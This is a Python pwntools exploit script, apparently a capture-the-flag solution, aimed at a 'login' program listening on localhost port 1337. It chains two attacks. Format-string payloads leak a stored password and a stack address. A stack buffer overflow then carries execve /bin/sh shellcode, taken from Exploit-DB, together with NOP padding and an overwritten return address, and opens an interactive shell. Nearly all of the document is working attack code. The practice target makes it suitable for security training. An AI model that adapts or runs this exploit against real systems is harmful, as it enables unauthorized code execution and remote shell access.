from pwn import *

#p = process("./login")  # start the ./login program
p = remote("127.0.0.1", 1337)

# PART 1: Exploit login()

print(p.recvuntil(b'What is the password:')) # receive until it asks us for password

# format string payload --%p--%p-- will contain the password
format_string = b"%p,%p,%p,%p,%p,%p,%p,%p,%p,%p,%p,%p,%p" + b"--%p--%p--\n" 

# send the format string
p.send(format_string)

# recive until it asks us to enter the password a second time
response = p.recvuntil(b'Try again:')

# extract the hex of the leaked password
first_word = response.split(b'--')[1].replace(b'0x', b'') # split at the -- to easily get to the leaked password 
second_word = response.split(b'--')[2].replace(b'0x', b'') # split at the -- to easily get to the leaked password


# generate the password
payload = b'' 
payload += bytes.fromhex(first_word.decode())[::-1]  # do the equivalent of echo "hex" | xxd -r -p | rev
payload += bytes.fromhex(second_word.decode())[::-1]
payload += b'\n'
print(payload)


# send the password to the target
p.send(payload)

# recive until it asks us who we are
print(p.recvuntil(b'Who are you?'))

# PART 2: Exploit real_login()


p.send(b'--%p--\n'); # leak base address

response = p.recvuntil(b"Pease enter the real password:")

leaked_address = response.split(b'--')[1].replace(b'0x', b'')

# the address of buffer is 432 bytes away from the leaked address
buffer_address = p64( int(leaked_address.decode(),16) + 432 ) 


# Use shellcode to spawn a shell on the target 
# shellcode is from 47008 on exploit DB
# searchsploit -x linux_x86-64/47008.c

shellcode = b'\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\xb0\x3b\x99\x0f\x05' 

padding = b'\x90' * (64 + 8 - len(shellcode))

exploit = shellcode + padding + buffer_address + b'\n'

p.send(exploit)

# now let us interact with the program manually from this point
p.interactive()

p.close()

